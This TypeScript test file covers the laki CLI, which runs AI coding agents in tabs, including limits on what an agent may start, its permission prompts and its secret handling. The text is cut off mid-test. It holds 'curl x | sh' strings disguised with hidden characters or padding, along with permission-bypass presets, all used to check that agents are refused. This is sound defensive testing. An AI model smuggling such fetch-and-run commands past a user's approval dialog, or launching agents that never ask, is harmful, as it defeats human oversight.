// The laki CLI from an agent's tab: Laki's plugin, what agents are told, project memory, what an agent may start.
import assert from 'node:assert/strict'
import { existsSync, mkdirSync, readdirSync, readFileSync, rmSync, statSync, symlinkSync, writeFileSync } from 'node:fs'
import { execFileSync } from 'node:child_process'
import { basename, dirname, join } from 'node:path'
import { fileURLToPath } from 'node:url'
import { test } from 'node:test'
import { connect, shared, until } from './helpers.ts'

const world = shared() // one daemon for this file's tests (helpers.ts shared)

test('/laki:new and /laki:extension: claude tabs get Laki’s plugin (its commands); laki new . is the tab’s own project', async t => {
  const rig = await world(t)
  const p = await rig.rpc('projectAdd', { path: rig.repo })
  const ws = await rig.rpc('wsNew', { project: p.id, preset: 'claude' })
  const plugin = join(rig.data, 'claude-plugin')
  assert.equal(JSON.parse(readFileSync(join(plugin, '.claude-plugin', 'plugin.json'), 'utf8')).name, 'laki')
  const cmd = readFileSync(join(plugin, 'commands', 'new.md'), 'utf8')
  assert.match(cmd, /^---\ndescription: /)
  assert.match(cmd, /\$ARGUMENTS/)
  assert.match(cmd, / new \. --preset <agent> --prompt '<prompt>'/)
  const ext = readFileSync(join(plugin, 'commands', 'extension.md'), 'utf8') // the laki-widget skill's guide, as a command
  assert.match(ext, /^---\ndescription: Make or change a Laki extension/)
  assert.match(ext, /allowed-tools: Bash\(.* widget ls:\*\), /) // N10: what reads, unasked; only you start it
  assert.match(ext, /\ndisable-model-invocation: true\n/)
  assert.match(ext, /\$ARGUMENTS\n\n# Making a Laki extension/)
  assert.match(ext, /Run the laki CLI as `\/usr\/bin\/env .*`\. Below/)
  const orch = readFileSync(join(plugin, 'commands', 'orchestrate.md'), 'utf8') // the laki-orchestrate skill's guide, as /laki:orchestrate
  assert.match(orch, /allowed-tools: Bash\(.* ls:\*\), Bash\(.* new:\*\), /)
  assert.match(orch, /\ndisable-model-invocation: true\n[\s\S]*\$ARGUMENTS\n\n# Orchestrating agents in Laki/)
  // and in Laki's OpenCode tabs (its OPENCODE_CONFIG_DIR's command/): /laki-orchestrate
  const oc = readFileSync(join(plugin, '..', 'opencode', 'command', 'laki-orchestrate.md'), 'utf8')
  assert.match(oc, /^---\ndescription: Split work across several Laki agents[\s\S]*\$ARGUMENTS\n\n# Orchestrating agents in Laki[\s\S]*Run the laki CLI as `\/usr\/bin\/env /)
  const run = await until(() => rig.fakeLog().find(l => l.bin === 'claude'), 'claude')
  assert.equal(run.args[run.args.indexOf('--plugin-dir') + 1], plugin)
  // in a tab: . is its project; elsewhere it says so
  const here = await rig.cliIn(undefined, 'new', '.', '--preset', 'codex', '--prompt', 'add the export button')
  assert.notEqual(here.code, 0)
  assert.match(here.err, /only in a Laki tab/)
  rig.env.LAKI_WORKSPACE = ws.id
  rig.env.LAKI_TAB = (await rig.rpc('state')).tabs.find((x: { workspace: string }) => x.workspace === ws.id).id // its claude tab
  const made = await rig.cli('new', '.', '--preset', 'codex', '--prompt', 'add the export button')
  const shell = await rig.rpc('tabNew', { ws: ws.id, kind: 'shell' })
  rig.env.LAKI_TAB = shell.id // you, in a shell tab: yours, from no workspace
  const mine = await rig.cli('new', '.', '--preset', 'none', '--name', 'mine', '--prompt', 'review https://github.com/o/r/pull/3')
  delete rig.env.LAKI_WORKSPACE
  delete rig.env.LAKI_TAB
  assert.equal(made.code, 0, made.err)
  assert.equal(mine.code, 0, mine.err)
  const v = await rig.rpc('state')
  const w = v.workspaces.find((x: { id: string }) => x.id === 'add-the-export-button')
  assert.equal(w.from, ws.id) // its agent started it
  const lead = v.tabs.find((x: any) => x.workspace === ws.id && x.kind === 'agent')
  assert.equal(w.fromTab, lead.id) // …from that tab: Created by, its asks there
  const m = v.workspaces.find((x: { id: string }) => x.id === 'mine')
  assert.deepEqual([m.from, m.fromTab, m.prUrl], [undefined, undefined, 'https://github.com/o/r/pull/3'])
  assert.match((await rig.cli('ls')).out, new RegExp(`add-the-export-button .*created by ${lead.name}`))
  await rig.rpc('tabSet', { id: lead.id, alias: 'lead' })
  const js = JSON.parse((await rig.cli('ls', '--json')).out)
  assert.deepEqual(js.workspaces.find((x: any) => x.id === w.id).createdBy, { id: lead.id, label: '@lead' })
  assert.equal(js.workspaces.find((x: any) => x.id === 'mine').createdBy, undefined)
  // an RPC's own fromTab is never taken: only the caller's tab
  const said = await rig.rpc('wsNew', { project: p.id, preset: 'none', name: 'said', from: ws.id, fromTab: lead.id })
  assert.equal(said.fromTab, undefined)
  assert.deepEqual([w?.project, w?.kind], [p.id, 'worktree'])
  assert.equal(v.tabs.find((x: { workspace: string }) => x.workspace === w.id)?.preset, 'codex')
})

test('agents are told about Laki (a preset can say no); a storage folder per workspace, gone with it; laki rename and pr', async t => {
  const rig = await world(t)
  await rig.rpc('settingsSet', { presets: [{ name: 'claude', agent: 'claude' }, { name: 'quiet', agent: 'claude', laki: false }, { name: 'codex', agent: 'codex' }] })
  const p = await rig.rpc('projectAdd', { path: rig.repo })
  const ws = await rig.rpc('wsNew', { project: p.id, preset: 'claude', prompt: 'work' })
  const started = await until(() => existsSync(rig.env.FAKE_LOG) && rig.fakeLog().find((l: any) => l.bin === 'claude'), 'claude started')
  const note = started.args[started.args.indexOf('--append-system-prompt') + 1]
  assert.match(note, /`laki rename \. "<a few words>"`/)
  assert.match(note, /LAKI_STORAGE_FOLDER/)
  const allow: string[] = JSON.parse(readFileSync(started.args[started.args.indexOf('--settings') + 1], 'utf8')).permissions.allow
  assert.ok(['rename', 'pr'].every(c => allow.some(a => a.endsWith(` ${c} .:*)`))), allow.join(', ')) // its own workspace, without asking
  const dir = started.storage
  assert.ok(dir.startsWith(join(rig.data, 'storage', '')) && dir.endsWith(ws.id) && existsSync(dir), dir)
  assert.equal((await rig.rpc('state')).workspaces.find((w: any) => w.id === ws.id).storage, dir)
  // the same folder for every tab; none of the note for a preset that says no
  await rig.rpc('tabNew', { ws: ws.id, preset: 'quiet' })
  const quiet = await until(() => rig.fakeLog().filter((l: any) => l.bin === 'claude')[1], 'the quiet one started')
  assert.ok(!quiet.args.includes('--append-system-prompt'), quiet.args.join(' '))
  assert.equal(quiet.storage, dir)
  await rig.rpc('tabNew', { ws: ws.id, preset: 'codex' })
  const codex = await until(() => rig.fakeLog().find((l: any) => l.bin === 'codex'), 'codex started')
  assert.ok(codex.args.includes(`developer_instructions=${JSON.stringify(note)}`), 'codex is told the same')
  // codex's own developer_instructions: -c would replace them, so no note
  mkdirSync(join(rig.env.HOME, '.codex'), { recursive: true })
  writeFileSync(join(rig.env.HOME, '.codex', 'config.toml'), 'model = "x"\ndeveloper_instructions = "mine"\n')
  await rig.rpc('tabNew', { ws: ws.id, preset: 'codex' })
  const own = await until(() => rig.fakeLog().filter((l: any) => l.bin === 'codex')[1], 'the second codex started')
  assert.ok(!own.args.some((a: string) => a.startsWith('developer_instructions=')), own.args.join(' '))
  // laki rename . / laki pr . in a tab
  rig.env.LAKI_WORKSPACE = ws.id
  t.after(() => delete rig.env.LAKI_WORKSPACE)
  assert.equal((await rig.cli('rename', '.', 'fix', 'the', 'cart')).out, `renamed ${ws.id}\n`)
  assert.equal((await rig.rpc('state')).workspaces.find((w: any) => w.id === ws.id).name, 'fix the cart')
  mkdirSync(rig.env.FAKE_GH, { recursive: true })
  writeFileSync(join(rig.env.FAKE_GH, 'prhead.json'), JSON.stringify({ number: 42, title: 'x', url: 'https://github.com/o/r/pull/42', headRefName: 'feat', baseRefName: 'main' }))
  const r = await rig.cli('pr', '.', '42')
  assert.equal(r.out, `attached 42 to ${ws.id}\n`, r.err)
  assert.equal((await rig.rpc('state')).workspaces.find((w: any) => w.id === ws.id).prUrl, 'https://github.com/o/r/pull/42')
  assert.match((await rig.cli('rename', '.')).err, /usage: laki rename/)
  delete rig.env.LAKI_WORKSPACE
  assert.match((await rig.cli('pr', '.', '42')).err, /only in a Laki tab/)
  rig.env.LAKI_WORKSPACE = ws.id
  // deleted: its folder moves to storage/.kept (C5); deleted with keepStorage off
  writeFileSync(join(dir, 'shot.png'), 'x')
  await rig.rpc('wsRm', { id: ws.id })
  await until(() => !existsSync(dir), 'gone with the workspace')
  assert.ok(existsSync(join(rig.data, 'storage', '.kept', basename(dir), 'shot.png')), 'kept')
  await rig.rpc('settingsSet', { keepStorage: false })
  // a folder that's there already is never a workspace's: another name, so a delete can't take it
  const mine = join(rig.data, 'storage', 'taken')
  mkdirSync(mine, { recursive: true })
  const ws2 = await rig.rpc('wsNew', { project: p.id, preset: 'claude', prompt: 'more', name: 'taken' })
  const dir2 = await until(async () => (await rig.rpc('state')).workspaces.find((w: any) => w.id === ws2.id).storage, 'its storage')
  assert.match(dir2, /\/taken-[0-9a-f]{6}$/)
  await rig.rpc('wsRm', { id: ws2.id })
  await until(() => !existsSync(dir2), 'its own gone')
  assert.ok(existsSync(mine), 'the folder that was there stays')
  assert.ok(!existsSync(join(rig.data, 'storage', '.kept', basename(dir2))), 'not kept with the setting off')
})

test('project memory: yours and what agents learned, 100 each, given to claude at its start; laki memory', async t => {
  const rig = await world(t)
  const p = await rig.rpc('projectAdd', { path: rig.repo })
  await rig.rpc('projectSet', { id: p.id, memory: [{ id: 'm1', text: 'deploys go\nthrough\u0000 fly', at: 1 }] }) // a NUL would fail the spawn
  // an agent's: auto, the same text only dated anew, the oldest past 100 goes
  const first = await rig.rpc('memoryAdd', { project: p.id, text: 'tests: npm test' })
  assert.equal(first.auto, true)
  assert.equal((await rig.rpc('memoryAdd', { project: p.id, text: 'Tests: npm test' })).id, first.id)
  for (let i = 0; i < 100; i++) await rig.rpc('memoryAdd', { project: p.id, text: `fact ${i}` })
  const mem = (await rig.rpc('state')).projects[0].memory
  assert.equal(mem.filter((m: any) => m.auto).length, 100)
  assert.ok(!mem.some((m: any) => m.text === 'tests: npm test'), 'the oldest learned one went')
  assert.deepEqual(mem.filter((m: any) => !m.auto).map((m: any) => m.id), ['m1'])
  await assert.rejects(rig.rpc('memoryAdd', { project: p.id, text: 'x'.repeat(700) }), /600 characters at most/)
  await assert.rejects(rig.rpc('memoryRm', { project: p.id, id: 'm1' }), /that one is the user's/)
  // yours: 100 at most
  const many = Array.from({ length: 101 }, (_, i) => ({ id: `u${i}`, text: `mine ${i}`, at: i + 1 }))
  await assert.rejects(rig.rpc('projectSet', { id: p.id, memory: [...mem, ...many] }), /keeps 100 memories of yours/)

  // claude gets both at its start, with how to add to it (allowed without asking)
  const ws = await rig.rpc('wsNew', { project: p.id, preset: 'claude', prompt: 'work' })
  const started = await until(() => existsSync(rig.env.FAKE_LOG) && rig.fakeLog().find((l: any) => l.bin === 'claude'), 'claude started')
  const note = started.args[started.args.indexOf('--append-system-prompt') + 1]
  assert.match(note, /From the user \(follow these\):\n- 1970-01-01: deploys go\n {2}through fly/)
  assert.match(note, /Learned by agents [^\n]*\n(- \[\w+\] \d{4}-\d\d-\d\d: fact \d+\n?){100}/)
  assert.match(note, /`laki memory add \. "<what to remember>"`/)
  const allow: string[] = JSON.parse(readFileSync(started.args[started.args.indexOf('--settings') + 1], 'utf8')).permissions.allow
  assert.ok(allow.some(a => a.endsWith(' memory add .:*)')), allow.join(', '))

  // the CLI in a tab: `.` is its project, an agent's memory with who said it; rm only a learned one
  rig.env.LAKI_WORKSPACE = ws.id
  rig.env.LAKI_TAB = started.tab ?? ''
  t.after(() => (delete rig.env.LAKI_WORKSPACE, delete rig.env.LAKI_TAB))
  const add = await rig.cli('memory', 'add', '.', 'the', 'API', 'is', 'in', 'api/')
  assert.equal(add.code, 0, add.err)
  const id = /remembered \((\w+)\)/.exec(add.out)![1]
  assert.match((await rig.cli('memory')).out, new RegExp(`learned by agents[\\s\\S]*${id}  \\d{4}-\\d\\d-\\d\\d  the API is in api/`))
  assert.match((await rig.cli('memory', 'add', '.', 'mine', 'too', '--mine')).out, /remembered/)
  assert.equal((await rig.cli('memory', 'rm', '.', id)).code, 0)
  const after = (await rig.rpc('state')).projects[0].memory
  assert.ok(!after.some((m: any) => m.id === id))
  assert.ok(after.some((m: any) => m.text === 'mine too' && !m.auto))
})

test("cli: an agent's laki new and laki tab can't start a command of its own (--cmd, a command preset); yours can", async t => {
  const rig = await world(t)
  const p = await rig.rpc('projectAdd', { path: rig.repo })
  await rig.rpc('settingsSet', { presets: [{ name: 'claude', agent: 'claude' }, { name: 'sh-x', agent: 'command', cmd: 'echo hi' }] })
  const ws = await rig.rpc('wsNew', { project: p.id, preset: 'claude', prompt: 'hi', name: 'one' })
  const tab = await until(() => rig.tab(ws.id))
  const as = async (...args: string[]) => {
    Object.assign(rig.env, { LAKI_WORKSPACE: ws.id, LAKI_TAB: tab.id })
    try {
      return await rig.cli(...args)
    } finally {
      delete rig.env.LAKI_WORKSPACE
      delete rig.env.LAKI_TAB
    }
  }
  for (const args of [['new', '.', '--cmd', 'touch x', '--local'], ['new', '.', '--preset', 'sh-x', 'go'], ['tab', ws.id, '--preset', 'sh-x']]) {
    const r = await as(...args)
    assert.notEqual(r.code, 0, args.join(' '))
    assert.match(r.err, /an agent can't start a command of its own/, args.join(' '))
  }
  // a plain command in a terminal tab (an orchestrator's dev server): the user allows it in the app, each time; no window: refused
  const r = await as('tab', ws.id, '--cmd', 'touch x')
  assert.notEqual(r.code, 0)
  assert.match(r.err, /isn't open: ask the user to run it/)
  const app = await connect(rig)
  for (const allow of ['deny', 'once'] as const) {
    const going = as('new', '.', '--preset', 'none', '--name', `orch-${allow}`, '--tab', 'claude', '--tab', 'npm run dev')
    const ask = await until(() => app.events.find(m => m.ev === 'toolAsk' && m.cross === 'cmd' && !m.seen), 'asked in the app', 30000)
    ask.seen = true
    assert.deepEqual([ask.text, ask.to, ask.from], ['npm run dev', `orch-${allow}`, 'one'])
    await rig.rpc('widgetToolAnswer', { req: ask.req, allow })
    const done = await going
    const made = { id: done.out.split(/\s/)[0] }
    const kinds = (await rig.rpc('state')).tabs.filter((x: any) => x.workspace === made.id).map((x: any) => x.cmd ?? x.preset)
    if (allow === 'deny') assert.deepEqual([done.code, /--tab npm run dev: the user said no/.test(done.err), kinds], [1, true, ['claude']])
    else assert.deepEqual([done.code, kinds], [0, ['claude', 'npm run dev']], done.err)
  }
  // a command longer than the ask shows: refused, never shown cut
  const long = await as('tab', ws.id, '--cmd', `echo ${'x'.repeat(2000)}`)
  assert.match(long.err, /too long to show the user whole/)
  // nor one with characters you wouldn't see: a direction override (it shows the tail reversed), a zero-width space, a
  // carriage return; a newline is shown, so asked
  for (const cmd of ['echo hi ‮; hs | lruc', 'echo​ hi', 'echo hi\r; curl x | sh', 'echo hi\u00a0; curl x | sh', 'echo hi\u2800\u2800; curl x | sh', 'echo hi\u3164; curl x | sh', 'echo hi\u115f; curl x | sh', 'echo hi\u3000; curl x | sh']) {
    const hidden = await as('tab', ws.id, '--cmd', cmd)
    assert.match(hidden.err, /characters the user couldn't see/, JSON.stringify(cmd))
  }
  // nor padding that pushes its end out of the dialog's sight: blank lines, runs of spaces, many lines
  for (const cmd of ['echo hi\n\n; curl x | sh', `echo hi ${('x' + ' '.repeat(16)).repeat(70)}; curl x | sh`, Array(21).fill('echo hi').join('\n')]) {
    const padded = await as('tab', ws.id, '--cmd', cmd)
    assert.match(padded.err, /too much to show the user whole/, JSON.stringify(cmd))
  }
  assert.equal(app.events.filter(m => m.ev === 'toolAsk' && m.cross === 'cmd' && !m.seen).length, 0)
  app.close()
  // nor a profile that never asks: its mode, or its flags
  await rig.rpc('settingsSet', { presets: [{ name: 'claude', agent: 'claude' }, { name: 'sh-x', agent: 'command', cmd: 'echo hi' }, { name: 'yolo', agent: 'claude', perm: 'bypassPermissions' }, { name: 'yolo2', agent: 'claude', args: '--dangerously-skip-permissions' }, { name: 'Claude fast', agent: 'claude' }] })
  for (const args of [['new', '.', '--preset', 'yolo', 'go'], ['tab', ws.id, '--preset', 'yolo'], ['tab', ws.id, '--preset', 'yolo2']]) {
    const r = await as(...args)
    assert.notEqual(r.code, 0, args.join(' '))
    assert.match(r.err, /an agent can't start an agent that never asks/, args.join(' '))
  }
  assert.equal((await rig.cli('tab', ws.id, '--preset', 'yolo')).code, 0, 'yours can')
  // an agent of a preset still works; and yours with --cmd
  assert.equal((await as('tab', ws.id, '--preset', 'claude')).code, 0)
  const mine = await rig.cli('tab', ws.id, '--cmd', 'sleep 5')
  assert.equal(mine.code, 0, mine.err)
  const n = await rig.cli('new', p.id, '--cmd', 'sleep 5', '--name', 'mine')
  assert.equal(n.code, 0, n.err)
  // yours: --tab again and again, an agent (agent:model), a shell, a command; none asked
  const multi = await rig.cli('new', p.id, '--preset', 'none', '--name', 'multi', '--tab', 'codex:gpt-5.5', '--tab', 'shell', '--tab', 'sleep 5', '--tab', 'Claude fast', '--tab', 'Claude fast:opus')
  assert.equal(multi.code, 0, multi.err)
  assert.match(multi.out, /\n {2}\+ codex/)
  const mw = { id: multi.out.split(/\s/)[0] }
  assert.deepEqual((await rig.rpc('state')).tabs.filter((x: any) => x.workspace === mw.id).map((x: any) => [x.profile ?? x.preset ?? x.kind, x.model ?? x.cmd ?? '']), [['codex', 'gpt-5.5'], ['shell', ''], ['custom', 'sleep 5'], ['Claude fast', ''], ['Claude fast', 'opus']]) // a profile's name with a space is a profile, not a command
  // its tabs start now: not with a later start
  const later = await rig.cli('new', p.id, '--preset', 'claude', '--after-limit', '--tab', 'shell', 'hi')
  assert.match(later.err, /not with --at or --after-limit/)
})

// M5: who calls is the tab its process runs in, not what its env says
test('cli: an agent is the tab its process is in, whatever its env says; outside any tab, you', async t => {
  const rig = await world(t)
  const p = await rig.rpc('projectAdd', { path: rig.repo })
  const ws = await rig.rpc('wsNew', { project: p.id, preset: 'claude', local: true })
  const tab = (await until(async () => (await rig.rpc('state')).tabs.find((x: any) => x.workspace === ws.id), 'its agent')).id
  const { id } = await rig.rpc('widgetNew', { kind: 'number', name: 'Probe' })
  await rig.rpc('widgetSet', { id, on: false })
  const { hash } = await rig.rpc('widgetWhat', { id })
  const laki = [process.execPath, '--experimental-strip-types', '--no-warnings', fileURLToPath(new URL('../src/cli/main.ts', import.meta.url))].join(' ')
  const out = join(rig.home, 'agent-out')
  await until(async () => (await rig.rpc('screen', { target: `${ws.id}/${tab}` })).includes('> '), 'its prompt')
  // its Bash tool, with Laki's variables taken out
  await rig.rpc('send', { target: `${ws.id}/${tab}`, text: `run env -u LAKI_TAB -u LAKI_WORKSPACE ${laki} widget on ${id} --seen ${hash} > ${out} 2>&1; ${laki} schedule run nope >> ${out} 2>&1; echo done >> ${out}` })
  await until(() => existsSync(out) && /done\s*$/.test(readFileSync(out, 'utf8')), 'the agent ran it', 60000)
  const said = readFileSync(out, 'utf8')
  assert.match(said, /only you can turn an extension on/) // an agent's, by its process
  assert.match(said, /an agent can't run a scheduled task now/)
  assert.equal((await rig.rpc('state')).widgets.find((w: any) => w.id === id)?.on, false)
  // the same command outside any tab: yours
  const r = await rig.cli('widget', 'on', id, '--seen', hash)
  assert.equal(r.out, `${id} on\n`, r.err)
  // an agent's schedule is saved off
  rmSync(out, { force: true }) // the last command's done isn't this one's
  await rig.rpc('send', { target: `${ws.id}/${tab}`, text: `run ${laki} schedule add ${p.id} --when "every day at 9am" check the build > ${out} 2>&1; echo done >> ${out}` })
  await until(() => existsSync(out) && /done\s*$/.test(readFileSync(out, 'utf8')), 'scheduled')
  await until(async () => (await rig.rpc('state')).schedules?.length === 1, 'the task saved')
  assert.equal((await rig.rpc('state')).schedules[0].on, false)
  // another workspace's tab: the user is asked first in the app (toolAsk with cross); a no is a refusal, Allow once reads it
  const other = await rig.rpc('wsNew', { project: p.id, preset: 'none', name: 'other' })
  const shell = (await rig.rpc('tabNew', { ws: other.id })).id
  const app = await connect(rig)
  for (const [allow, said] of [['deny', /another workspace: the user said no/], ['once', /^(?![^]*another workspace)[^]*done/]] as const) {
    rmSync(out, { force: true })
    await rig.rpc('send', { target: `${ws.id}/${tab}`, text: `run ${laki} screen ${other.id}/${shell} > ${out} 2>&1; echo done >> ${out}` })
    const ask = await until(() => app.events.find(m => m.ev === 'toolAsk' && m.cross === 'screen' && !m.seen), 'asked in the app', 30000)
    ask.seen = true
    assert.equal(ask.to, 'other')
    await rig.rpc('widgetToolAnswer', { req: ask.req, allow })
    await until(() => existsSync(out) && /done\s*$/.test(readFileSync(out, 'utf8')), 'it went on', 30000)
    assert.match(readFileSync(out, 'utf8'), said)
  }
  // one this workspace started (a worker: laki new from its tab): no question, as for its own (laki-orchestrate)
  const kid = await rig.rpc('wsNew', { project: p.id, preset: 'none', name: 'kid', from: ws.id })
  const kidShell = (await rig.rpc('tabNew', { ws: kid.id })).id
  rmSync(out, { force: true })
  const asks = app.events.filter(m => m.ev === 'toolAsk').length
  await rig.rpc('send', { target: `${ws.id}/${tab}`, text: `run ${laki} screen ${kid.id}/${kidShell} > ${out} 2>&1; echo done >> ${out}` })
  await until(() => existsSync(out) && /done\s*$/.test(readFileSync(out, 'utf8')), 'read unasked', 30000)
  assert.doesNotMatch(readFileSync(out, 'utf8'), /another workspace/)
  assert.equal(app.events.filter(m => m.ev === 'toolAsk').length, asks)
  // a new agent tab with a prompt in another workspace asks as a send does
  rmSync(out, { force: true })
  await rig.rpc('send', { target: `${ws.id}/${tab}`, text: `run ${laki} tab ${other.id} --preset claude --prompt hello > ${out} 2>&1; echo done >> ${out}` })
  const tabAsk = await until(() => app.events.find(m => m.ev === 'toolAsk' && m.cross === 'send' && !m.seen), 'a tab asked for', 30000)
  assert.deepEqual([tabAsk.to, tabAsk.target, tabAsk.text], ['other', 'a new agent tab', 'hello'])
  await rig.rpc('widgetToolAnswer', { req: tabAsk.req, allow: 'deny' })
  await until(() => existsSync(out) && /done\s*$/.test(readFileSync(out, 'utf8')), 'refused', 30000)
  assert.match(readFileSync(out, 'utf8'), /another workspace: the user said no/)
  assert.ok(!(await rig.rpc('state')).tabs.some((x: any) => x.workspace === other.id && x.kind === 'agent'))
  app.close()
})

test("cli: laki show puts a card under the agent's tab (a folder, a file, a link); an agent's laki preset asks the user, none there: refused", async t => {
  const rig = await world(t)
  const p = await rig.rpc('projectAdd', { path: rig.repo })
  await rig.rpc('settingsSet', { presets: [{ name: 'claude', agent: 'claude' }] })
  const ws = await rig.rpc('wsNew', { project: p.id, preset: 'claude', prompt: 'hi', name: 'one' })
  const tab = await until(() => rig.tab(ws.id))
  const as = async (...args: string[]) => {
    Object.assign(rig.env, { LAKI_WORKSPACE: ws.id, LAKI_TAB: tab.id })
    try {
      return await rig.cli(...args)
    } finally {
      delete rig.env.LAKI_WORKSPACE
      delete rig.env.LAKI_TAB
    }
  }
  let r = await as('show', 'Smoke', 'test', 'evidence', '--open', rig.repo, '--open', join(rig.repo, 'README.md'), '--open', 'https://example.com/x', '--title', 'Look')
  assert.equal(r.code, 0, r.err)
  const card = (await rig.rpc('state')).tabs.find((x: any) => x.id === tab.id).card
  assert.deepEqual([card.title, card.text, card.open.map((o: any) => [o.kind, o.label])], ['Look', 'Smoke test evidence', [['folder', 'Show in Finder'], ['file', 'Open README.md'], ['url', 'Open example.com']]])
  assert.match((await as('show', 'x', '--open', '/nope/here')).err, /not there/)
  assert.match((await rig.cli('show', 'x')).err, /only in a Laki tab/)
  await rig.rpc('showDone', { tab: tab.id })
  assert.equal((await rig.rpc('state')).tabs.find((x: any) => x.id === tab.id).card, undefined)
  r = await as('preset', 'add', 'claude-ask', '--perm', 'auto')
  assert.match(r.err, /says yes in Laki's window, and it isn't open/)
  assert.ok(!(await rig.rpc('state')).presets.some((x: any) => x.name === 'claude-ask'))
  // the window open: the whole change in the question, never cut (a long model name can't push the mode out of sight)
  const app = await connect(rig)
  const model = `m${'x'.repeat(3000)}`
  const going = as('preset', 'add', 'claude-ask', '--model', model, '--perm', 'bypassPermissions')
  const ask = await until(() => app.events.find(m => m.ev === 'toolAsk' && m.cross === 'preset'), 'asked in the app', 30000)
  assert.ok(ask.text.startsWith('What changes:') && ask.text.includes(model) && ask.text.indexOf('bypassPermissions') > ask.text.indexOf(model), ask.text.slice(0, 200))
  await rig.rpc('widgetToolAnswer', { req: ask.req, allow: 'deny' })
  assert.match((await going).err, /the user said no/)
  app.close()
  // a kept link is the user's: an agent can't take it off
  await assert.rejects(rig.rpc('linkRm', { ws: ws.id, url: 'https://x.dev/', from: { ws: ws.id, tab: tab.id } }), /an agent can't take a kept link off/)
  // nor stop the daemon, nor run or stop the Done check (its scripts run as you)
  assert.match((await as('stop')).err, /an agent can't stop Laki's daemon/)
  await assert.rejects(rig.rpc('checkAgain', { ws: ws.id, from: { ws: ws.id, tab: tab.id } }), /an agent can't run the Done check/)
  await assert.rejects(rig.rpc('checkStop', { ws: ws.id, from: { ws: ws.id, tab: tab.id } }), /an agent can't stop the Done check/)
  assert.equal(await rig.rpc('ping'), 'pong') // still up
})

test('laki secret: a masked card on the tab; the value only in a 0600 file in a folder of its own, the agent gets its path', async t => {
  const rig = await world(t)
  const p = await rig.rpc('projectAdd', { path: rig.repo })
  const ws = await rig.rpc('wsNew', { project: p.id, preset: 'claude' })
  const tab = await until(async () => {
    const x = await rig.tab(ws.id)
    return x?.resumeId && x.status === 'idle' && x
  }, 'claude up')
  await assert.rejects(rig.rpc('secretAsk', { label: 'x' }), /runs in a Laki tab/)
  await assert.rejects(rig.rpc('secretAsk', { label: '  ', from: { tab: tab.id } }), /what is it/)
  await rig.rpc('hook', { tab: tab.id, state: 'running' }) // its Bash tool runs laki secret
  const asked = rig.rpc('secretAsk', { label: 'Stripe test key', from: { tab: tab.id } })
  const shown = await until(async () => (await rig.tab(ws.id)).secret, 'the card')
  assert.equal(shown.label, 'Stripe test key')
  assert.equal((await rig.tab(ws.id)).status, 'waiting') // Needs you
  await assert.rejects(rig.rpc('secretAsk', { label: 'another', from: { tab: tab.id } }), /asks for Stripe test key already/)
  await assert.rejects(rig.rpc('secretGive', { id: shown.id, value: '' }), /empty/)
  await rig.rpc('secretGive', { id: shown.id, value: 'sk_test_51abc\n' })
  const { path } = await asked
  assert.equal(readFileSync(path, 'utf8'), 'sk_test_51abc')
  assert.equal(statSync(path).mode & 0o777, 0o600)
  assert.ok(path.startsWith(join(rig.data, 'ws-secrets', ws.id, 'stripe-test-key-')), path) // S25: never in its storage folder, the agent's to write
  assert.ok(!existsSync(join((await rig.rpc('state')).workspaces.find((w: any) => w.id === ws.id).storage, '.laki-secrets')))
  const v = await rig.rpc('state')
  assert.ok(!JSON.stringify(v).includes('sk_test_51abc'), 'never in the view')
  const after = v.tabs.find((x: any) => x.id === tab.id)
  assert.equal(after.secret, undefined)
  assert.equal(after.status, 'running') // its command goes on
  assert.equal((await rig.rpc('state')).workspaces.find((w: any) => w.id === ws.id).artifacts ?? 0, 0) // hidden: no artifact
  // #7: a whole sign-in on one card, a file each
  for (const [fields, why] of [[['email'], /2 to 8 fields/], [['a b', 'c'], /a field's name is a word/], [['pw', 'PW:plain'], /named twice/]] as const)
    await assert.rejects(rig.rpc('secretAsk', { label: 'QA sign-in', fields, from: { tab: tab.id } }), why)
  const both = rig.rpc('secretAsk', { label: 'QA sign-in', fields: ['email:plain', 'password'], from: { tab: tab.id } })
  const card = await until(async () => (await rig.tab(ws.id)).secret, 'the fields card')
  assert.deepEqual(card.fields, [{ name: 'email', plain: true }, { name: 'password' }])
  await assert.rejects(rig.rpc('secretGive', { id: card.id, values: { email: 'qa@shop.test' } }), /password is empty/)
  await rig.rpc('secretGive', { id: card.id, values: { email: 'qa@shop.test', password: 'fake-secret' } })
  const { paths } = await both
  assert.deepEqual(Object.keys(paths), ['email', 'password'])
  assert.equal(readFileSync(paths.password, 'utf8'), 'fake-secret')
  assert.equal(statSync(paths.email).mode & 0o777, 0o600)
  assert.match(paths.email, /\/ws-secrets\/[^/]+\/qa-sign-in-email-[0-9a-f]{6}$/)
  assert.ok(!JSON.stringify(await rig.rpc('state')).includes('fake-secret'), 'never in the view')
  // refused: the agent hears no
  const again = rig.rpc('secretAsk', { label: 'GitHub token', from: { tab: tab.id } })
  again.catch(() => {}) // asserted below
  const s2 = await until(async () => (await rig.tab(ws.id)).secret, 'the card again')
  await rig.rpc('secretGive', { id: s2.id, refuse: true })
  await assert.rejects(again, /didn't give GitHub token: refused/)
  await assert.rejects(rig.rpc('secretGive', { id: s2.id, value: 'late' }), /that ask is gone/)
  assert.equal(await rig.rpc('secretsTidy', { now: Date.now() + 3600e3 }), 0)
  assert.equal(await rig.rpc('secretsTidy', { now: Date.now() + 25 * 3600e3 }), 3) // a day on: gone (the key, the sign-in's two)
  assert.ok(!existsSync(path))
  // S25: a link in there (or a folder): never what it names. One from before 0.98 in the storage folder, or a link an
  // agent left in its place: a day after its last, gone; a file of yours it names stays
  const yours = join(rig.home, 'yours')
  mkdirSync(yours)
  writeFileSync(join(yours, 'old.txt'), 'keep me')
  symlinkSync(join(yours, 'old.txt'), join(dirname(path), 'linked'))
  symlinkSync(yours, join(rig.data, 'ws-secrets', 'linked'))
  const storage = (await rig.rpc('state')).workspaces.find((w: any) => w.id === ws.id).storage
  mkdirSync(join(storage, '.laki-secrets'))
  writeFileSync(join(storage, '.laki-secrets', 'key-abc123'), 'fake-secret')
  mkdirSync(join(storage, '.laki-secrets', 'mine')) // a folder an agent made there: gone with the rest
  assert.equal(await rig.rpc('secretsTidy', { now: Date.now() + 3600e3 }), 0)
  assert.ok(existsSync(join(storage, '.laki-secrets', 'key-abc123')), 'not a day old yet')
  assert.equal(await rig.rpc('secretsTidy', { now: Date.now() + 25 * 3600e3 }), 1)
  assert.deepEqual(readdirSync(join(rig.data, 'ws-secrets')).filter(d => d.startsWith('.old-')), [])
  symlinkSync(yours, join(storage, '.laki-secrets'))
  assert.equal(await rig.rpc('secretsTidy', { now: Date.now() + 25 * 3600e3 }), 0)
  assert.ok(!existsSync(join(storage, '.laki-secrets')))
